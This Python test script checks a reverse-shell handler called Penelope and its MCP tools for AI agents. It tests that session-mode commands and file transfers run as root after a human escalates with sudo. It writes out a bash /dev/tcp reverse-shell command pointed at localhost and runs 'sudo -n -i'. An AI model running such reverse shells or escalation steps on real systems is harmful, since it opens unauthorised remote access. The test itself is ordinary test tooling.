#!/usr/bin/env python3
"""MCP same-session test: the AI must share the human's interactive shell.

Scenario: Penelope connects to a shell as a normal user, deploys the Python
agent, then the human runs `sudo -i` in the interactive session.  MCP
exec/upload/download (mode="session" / same_session=true) must run as root in
that same shell, while the old agent-fork path stays the original user.
"""

import argparse
import os
import sys
import tempfile
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from harness import (  # noqa: E402
	ALPINE_REVERSE_SHELL,
	BASH_REVERSE_SHELL,
	PenelopeProcess,
)


def check(condition, message, penelope=None):
	if condition:
		return
	detail = message
	if penelope is not None:
		detail += "\n--- penelope output (tail) ---\n" + penelope.text()[-3000:]
		logs = penelope.docker_logs()
		if logs:
			detail += "\n--- docker logs ---\n" + logs[-2000:]
	raise AssertionError(detail)


def run(args):
	target_user = args.target_user
	penelope = PenelopeProcess()
	try:
		penelope.start()
		if args.target_image:
			reverse_cmd = (args.reverse_shell or ALPINE_REVERSE_SHELL).format(port=penelope.listener_port)
			penelope.start_docker_target(
				args.target_image,
				reverse_cmd,
				workdir=args.workdir,
			)
		else:
			reverse_cmd = f"su - {target_user} -c \"bash -c 'exec bash -i >& /dev/tcp/127.0.0.1/{{port}} 0>&1'\""
			reverse_cmd = reverse_cmd.format(port=penelope.listener_port)
			penelope.start_local_target(reverse_cmd, cwd="/tmp")

		session = penelope.wait_session()
		sid = session["id"]
		output = penelope.wait_upgrade()
		info = penelope.call_tool("get_session_info", {"session_id": sid, "refresh": False})
		check(info["agent"] is True, f"expected Python agent, got {info}", penelope)
		check("Agent deployed via" in output, "missing 'Agent deployed via' log", penelope)

		whoami = penelope.call_tool("exec_in_session", {
			"session_id": sid, "command": "whoami", "mode": "session",
		})["output"].strip()
		check(whoami == target_user, f"expected initial user {target_user!r}, got {whoami!r}", penelope)

		# Make sure the session is attached so we can act as the human user.
		if "Interacting with session" not in penelope.text():
			penelope.write(f"interact {sid}\n")
			deadline = time.time() + 10
			while time.time() < deadline:
				penelope.pump(0.1)
				if "Interacting with session" in penelope.text():
					break
			check("Interacting with session" in penelope.text(), "could not attach session", penelope)

		# Human escalates to root in the interactive shell.
		penelope.write("sudo -n -i\n")
		time.sleep(1.5)
		penelope.pump(0.5)

		session_whoami = None
		deadline = time.time() + 15
		while time.time() < deadline:
			penelope.pump(0.1)
			session_whoami = penelope.call_tool("exec_in_session", {
				"session_id": sid, "command": "whoami", "mode": "session",
			})["output"].strip()
			if session_whoami == "root":
				break
			time.sleep(0.5)
		check(session_whoami == "root", f"session mode did not become root: {session_whoami!r}", penelope)

		agent_whoami = penelope.call_tool("exec_in_session", {
			"session_id": sid, "command": "whoami", "mode": "agent",
		})["output"].strip()
		check(agent_whoami == target_user, f"agent mode should stay {target_user!r}, got {agent_whoami!r}", penelope)

		refreshed = penelope.call_tool("get_session_info", {"session_id": sid})
		check(refreshed["user"] == "root", f"get_session_info user not refreshed: {refreshed}", penelope)
		check(refreshed["cwd"] == "/root", f"get_session_info cwd not refreshed: {refreshed}", penelope)

		with tempfile.NamedTemporaryFile(delete=False, prefix="penelope-root-", suffix=".txt") as f:
			f.write(b"root-same-session-upload\n")
			local_path = f.name
		os.chmod(local_path, 0o644)
		name = os.path.basename(local_path)
		try:
			uploaded = penelope.call_tool("upload_to_session", {
				"session_id": sid, "local_path": local_path, "remote_path": "/root",
				"same_session": True,
			})
			check(uploaded.get("uploaded"), f"same-session upload to /root failed: {uploaded}", penelope)
			content = penelope.call_tool("exec_in_session", {
				"session_id": sid, "command": f"cat /root/{name}", "mode": "session",
			})["output"]
			check("root-same-session-upload" in content, f"uploaded content mismatch: {content!r}", penelope)
			downloaded = penelope.call_tool("download_from_session", {
				"session_id": sid, "remote_path": f"/root/{name}", "same_session": True,
			})
			paths = downloaded.get("downloaded") or []
			check(paths, f"same-session download from /root failed: {downloaded}", penelope)
			data = Path(paths[0]).read_bytes()
			check(b"root-same-session-upload" in data, f"downloaded content mismatch: {data!r}", penelope)

			agent_upload = penelope.call_tool("upload_to_session", {
				"session_id": sid, "local_path": local_path, "remote_path": "/root",
				"same_session": False,
			})
			check(not agent_upload.get("uploaded"), f"agent-mode upload to /root unexpectedly succeeded: {agent_upload}", penelope)
		finally:
			try:
				os.unlink(local_path)
			except OSError:
				pass

		print(
			f"PASS target={args.target_image or ('local:' + target_user)} "
			f"session_user={session_whoami} agent_user={agent_whoami} cwd={refreshed['cwd']}"
		)
	finally:
		penelope.close()


def main():
	parser = argparse.ArgumentParser()
	parser.add_argument("--target-image", help="Docker image with Python + sudo user (omit for local target)")
	parser.add_argument("--target-user", default="tester", help="Non-root target username")
	parser.add_argument("--workdir", default="/home/tester")
	parser.add_argument("--reverse-shell", help="Reverse shell command template with {port}")
	args = parser.parse_args()
	try:
		run(args)
	except Exception as e:
		print(f"FAIL: {e}", file=sys.stderr)
		return 1
	return 0


if __name__ == "__main__":
	sys.exit(main())
